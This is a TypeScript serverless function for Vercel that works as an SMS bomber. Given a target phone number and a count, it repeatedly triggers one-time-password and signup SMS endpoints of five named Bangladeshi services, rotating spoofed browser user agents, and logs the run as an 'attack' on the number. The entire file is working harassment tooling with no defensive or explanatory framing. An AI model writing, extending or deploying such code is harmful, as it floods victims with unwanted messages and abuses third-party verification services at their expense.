import { VercelRequest, VercelResponse } from '@vercel/node';
import axios from 'axios';

const getRandomUserAgent = () => {
  const versions = ['120.0.0.0', '121.0.0.0', '122.0.0.0', '135.0.0.0'];
  const version = versions[Math.floor(Math.random() * versions.length)];
  return `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version} Safari/537.36`;
};

const apis = [
  async (number: string) => {
    try {
      const res = await axios.post('https://api.shikho.com/auth/v2/send/sms', {
        phone: `88${number}`,
        type: 'student',
        auth_type: 'signup',
        vendor: 'shikho',
      }, { headers: { 'User-Agent': getRandomUserAgent() } });
      return res.status === 200;
    } catch (e) { return false; }
  },
  async (number: string) => {
    try {
      const res = await axios.post('https://api.apex4u.com/api/auth/login', { phoneNumber: number }, { headers: { 'User-Agent': getRandomUserAgent() } });
      return res.status === 200;
    } catch (e) { return false; }
  },
  async (number: string) => {
    try {
      const res = await axios.post('https://app.deshal.net/api/auth/login', { phone: number }, { headers: { 'User-Agent': getRandomUserAgent() } });
      return res.status === 200;
    } catch (e) { return false; }
  },
  async (number: string) => {
    try {
      const res = await axios.post('https://api.osudpotro.com/api/v1/users/send_otp', {
        mobile: `+88-${number}`,
        deviceToken: 'web',
        language: 'en',
        os: 'web',
      }, { headers: { 'User-Agent': getRandomUserAgent() } });
      return res.status === 200;
    } catch (e) { return false; }
  },
  async (number: string) => {
    try {
      const res = await axios.post('https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp', {
        phone: number,
        language: "en",
        email: ""
      }, { headers: { 'User-Agent': getRandomUserAgent() } });
      return res.status === 200;
    } catch (e) { return false; }
  }
];

export default async function handler(req: VercelRequest, res: VercelResponse) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { number, amount } = req.body;

  if (!number || !amount) {
    return res.status(400).json({ error: 'Number and amount are required' });
  }

  const limit = Math.min(parseInt(amount), 50);
  let successCount = 0;
  const logs: string[] = [];

  logs.push(`[SYSTEM] Vercel Serverless Node starting attack on ${number}...`);

  for (let i = 0; i < limit; i++) {
    const apiIndex = i % apis.length;
    const success = await apis[apiIndex](number);
    if (success) {
      successCount++;
      logs.push(`[SUCCESS] Vercel Layer packet received (Node ${apiIndex + 1})`);
    } else {
      logs.push(`[FAILED] Node ${apiIndex + 1} rejected packet`);
    }
  }

  logs.push(`[SYSTEM] Completed at ${new Date().toISOString()}`);

  return res.status(200).json({ success: true, count: successCount, logs });
}
